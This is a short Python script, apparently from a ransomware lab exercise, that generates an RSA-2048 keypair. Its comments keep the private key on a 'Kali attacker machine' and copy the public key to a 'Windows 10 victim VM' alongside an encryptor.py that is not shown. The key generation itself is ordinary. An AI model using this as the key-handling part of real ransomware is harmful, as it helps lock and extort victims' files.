"""
generate_keys.py - Run this ONCE on your Kali attacker machine.
Generates RSA-2048 keypair.
  - private_key.pem  → stays on Kali (used to decrypt recovered AES key)
  - public_key.pem   → copy to the Windows 10 victim VM alongside encryptor.py
"""

from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

def generate_keypair():
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
    )

    # Save private key (KEEP THIS ON KALI)
    with open("private_key.pem", "wb") as f:
        f.write(private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption()
        ))

    # Save public key (COPY THIS TO VICTIM VM)
    public_key = private_key.public_key()
    with open("public_key.pem", "wb") as f:
        f.write(public_key.public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo
        ))

    print("[+] RSA-2048 keypair generated.")
    print("    private_key.pem  -> keep on Kali attacker machine")
    print("    public_key.pem   -> copy to Windows 10 victim VM")

if __name__ == "__main__":
    generate_keypair()
